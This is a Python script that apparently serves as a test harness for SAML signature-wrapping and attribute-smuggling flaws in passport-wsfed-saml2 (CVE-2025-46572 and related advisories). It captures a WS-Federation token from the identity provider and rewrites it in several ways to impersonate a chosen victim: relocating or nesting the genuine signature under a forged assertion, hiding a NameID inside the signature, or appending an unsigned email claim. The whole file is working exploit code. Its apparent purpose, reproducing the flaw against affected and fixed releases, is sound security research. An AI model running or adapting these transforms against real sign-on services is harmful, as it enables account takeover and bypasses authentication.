"""Browser for passport-wsfed-saml2 CVE-2025-46572 (GHSA-wjmp-wphq-jvqf), WS-Federation passive profile, through the
MSC Logger proxy. Starts the SP sign-in (/login -> IdP with wa=wsignin1.0), takes the IdP's RequestSecurityTokenResponse
(wresult), applies the transform, posts wa/wresult/wctx to the SP's wreply (/acs) and prints the outcome.

Transforms (the SAME wire message is given to the affected and the fixed release):
  none               post the wresult issued by the IdP (conforming)
  relocate-sig V     signature relocation, variant that passport-wsfed-saml2 4.6.3 accepts: a forged outer Assertion
                     (NameID = V, same audience/recipient/validity as the genuine one) is placed first in the token; the
                     genuine signed Assertion is nested in its Advice WITHOUT its ds:Signature, and the genuine
                     ds:Signature (valid over the genuine content) is moved to be a direct child of the forged outer
                     Assertion (the position the 4.6.3 check /Assertion/Signature reads).
  sig-object V       identity content inside the genuine Signature (Object/saml:Subject/saml:NameID = V). The
                     signed Assertion content is unchanged; no second Assertion element is added.
  relocate-nested V  the A13 transform (GHSA-5wrg-8fxp-cx9r): the genuine signed Assertion, Signature included, is nested
                     in the Advice of the forged outer Assertion (a descendant Signature). Supplementary probe only.
Usage: wsfed_browser.py --proxy URL --sp URL --idp URL --acs PATH --login PATH --app PATH --audience WTREALM --transform T [V]
"""
import html, os, re, sys, urllib.parse
from xml.dom import minidom
import requests

a = sys.argv[1:]
def opt(n, d=None): return a[a.index(n) + 1] if n in a else d
s = requests.Session()
s.trust_env = False
if '--proxy' in a: s.proxies = {'http': opt('--proxy')}
SP, IDP, ACS, APP, LOGIN = opt('--sp'), opt('--idp'), opt('--acs'), opt('--app'), opt('--login', '/login')
WTREALM = opt('--audience')
T = a[a.index('--transform') + 1:]
A = 'urn:oasis:names:tc:SAML:2.0:assertion'
DS = 'http://www.w3.org/2000/09/xmldsig#'
FAR = '2099-01-01T00:00:00.000Z'


def follow(url, data=None, hops=10):
    r = None
    for _ in range(hops):
        for c in s.cookies: c.secure = False
        r = s.request('POST' if data is not None else 'GET', url, data=data, allow_redirects=False, timeout=30); data = None
        loc = r.headers.get('Location'); print('  %s %s' % (r.status_code, urllib.parse.urlparse(url).path))
        if not loc: return r, url
        url = urllib.parse.urljoin(url, loc)
    return r, url


def fields(body):
    return {m.group(1): html.unescape(m.group(2))
            for m in re.finditer(r'<input[^>]*\bname="([^"]+)"[^>]*\bvalue="([^"]*)"', body, re.I | re.S)}


def _issuer(assertion):
    for n in assertion.childNodes:
        if n.nodeType == 1 and n.localName == 'Issuer':
            return n.firstChild.nodeValue
    return IDP


def _outer(d, genuine, victim):
    outer = ('<saml:Assertion xmlns:saml="%s" Version="2.0" ID="_relocated" IssueInstant="2020-01-01T00:00:00.000Z">'
             '<saml:Issuer>%s</saml:Issuer>'
             '<saml:Subject><saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">%s</saml:NameID>'
             '<saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">'
             '<saml:SubjectConfirmationData Recipient="%s" NotOnOrAfter="%s"/></saml:SubjectConfirmation></saml:Subject>'
             '<saml:Conditions NotBefore="2020-01-01T00:00:00.000Z" NotOnOrAfter="%s"><saml:AudienceRestriction>'
             '<saml:Audience>%s</saml:Audience></saml:AudienceRestriction></saml:Conditions>'
             '<saml:AuthnStatement AuthnInstant="2020-01-01T00:00:00.000Z"><saml:AuthnContext>'
             '<saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:unspecified</saml:AuthnContextClassRef>'
             '</saml:AuthnContext></saml:AuthnStatement><saml:Advice/></saml:Assertion>') % (
                 A, _issuer(genuine), victim, ACS_FULL, FAR, FAR, WTREALM)
    return d.importNode(minidom.parseString(outer).documentElement, True)


def _child(el, local, ns=None):
    for n in el.childNodes:
        if n.nodeType == 1 and n.localName == local and (ns is None or n.namespaceURI == ns):
            return n
    return None


def relocate_sig(wresult, victim):
    d = minidom.parseString(wresult)
    rst = d.getElementsByTagNameNS('*', 'RequestedSecurityToken')[0]
    genuine = _child(rst, 'Assertion')
    sig = _child(genuine, 'Signature', DS)
    assert sig is not None, 'IdP token has no enveloped signature'
    genuine.removeChild(sig)                                   # the signature leaves the genuine element
    outer = _outer(d, genuine, victim)
    advice = _child(outer, 'Advice')
    rst.replaceChild(outer, genuine)
    advice.appendChild(genuine)                                # genuine signed content, unsigned wrapper inside Advice
    issuer = _child(outer, 'Issuer')
    outer.insertBefore(sig, issuer.nextSibling)                # ds:Signature as a direct child of the outer Assertion
    return d.toxml()


def smuggle_attr(wresult, victim):
    # CVE-2025-46573 attribute smuggling: the genuine signed Assertion is kept byte-exact (its signature stays
    # valid). An UNSIGNED saml:AttributeStatement carrying the emailaddress claim set to the victim is appended
    # as a sibling INSIDE the RequestedSecurityToken, AFTER the genuine Assertion. passport-wsfed-saml2 4.6.3
    # reads attributes with `.//AttributeStatement/Attribute` over the whole token, so the smuggled attribute is
    # collected and (being last in document order) overwrites the genuine email claim. No second Assertion is
    # added, so the one-Assertion guard (CVE-2022-23505 fix) is not triggered.
    d = minidom.parseString(wresult)
    rst = d.getElementsByTagNameNS('*', 'RequestedSecurityToken')[0]
    genuine = _child(rst, 'Assertion')
    smuggled = ('<saml:AttributeStatement xmlns:saml="%s">'
                '<saml:Attribute Name="http://schemas.xmlsoap.org/ws/2005/05/identity/claims/emailaddress">'
                '<saml:AttributeValue>%s</saml:AttributeValue></saml:Attribute>'
                '</saml:AttributeStatement>') % (A, victim)
    node = d.importNode(minidom.parseString(smuggled).documentElement, True)
    if genuine.nextSibling:
        rst.insertBefore(node, genuine.nextSibling)
    else:
        rst.appendChild(node)
    return d.toxml()


def relocate_nested(wresult, victim):
    d = minidom.parseString(wresult)
    rst = d.getElementsByTagNameNS('*', 'RequestedSecurityToken')[0]
    genuine = _child(rst, 'Assertion')
    outer = _outer(d, genuine, victim)
    advice = _child(outer, 'Advice')
    rst.replaceChild(outer, genuine)
    advice.appendChild(genuine)
    return d.toxml()


def sig_object(wresult, victim):
    # identity content INSIDE the genuine ds:Signature (in a ds:Object): the enveloped-signature transform removes the
    # whole Signature before the digest, so the signed content is unchanged and SignatureValue still verifies; no
    # second Assertion element is added (the one-Assertion guard of 4.6.x is not triggered).
    d = minidom.parseString(wresult)
    rst = d.getElementsByTagNameNS('*', 'RequestedSecurityToken')[0]
    genuine = _child(rst, 'Assertion')
    sig = _child(genuine, 'Signature', DS)
    assert sig is not None, 'IdP token has no enveloped signature'
    obj = d.createElementNS(DS, 'Object')          # default xmldsig namespace of the Signature, no prefix
    subj = d.createElementNS(A, 'saml:Subject')
    nid = d.createElementNS(A, 'saml:NameID')
    nid.setAttribute('Format', 'urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified')
    nid.appendChild(d.createTextNode(victim))
    subj.appendChild(nid); obj.appendChild(subj); sig.appendChild(obj)
    return d.toxml()


ACS_FULL = None  # set below from --acs and --sp


# 1. SP sign-in -> IdP -> auto-POST form with wresult
ACS_FULL = SP + ACS
r, url = follow(SP + LOGIN)
form = fields(r.text)
assert 'wresult' in form, 'IdP did not return a wresult form: ' + r.text[:200]
# 2. transform the token on the wire
if T[0] == 'relocate-sig':
    form['wresult'] = relocate_sig(form['wresult'], T[1])
elif T[0] == 'relocate-nested':
    form['wresult'] = relocate_nested(form['wresult'], T[1])
elif T[0] == 'sig-object':
    form['wresult'] = sig_object(form['wresult'], T[1])
elif T[0] == 'smuggle-attr':
    form['wresult'] = smuggle_attr(form['wresult'], T[1])
elif T[0] != 'none':
    raise SystemExit('unknown transform ' + T[0])
if os.environ.get('WSFED_DUMP'): open(os.environ['WSFED_DUMP'], 'w').write(form['wresult'])
# 3. post to the SP wreply (/acs); on success the SP redirects to /app
post = {'wa': form.get('wa', 'wsignin1.0'), 'wresult': form['wresult'], 'wctx': form.get('wctx', '')}
r, url = follow(SP + ACS, post)
print('outcome:', r.status_code, urllib.parse.urlparse(url).path,
      re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', r.text))[:160])
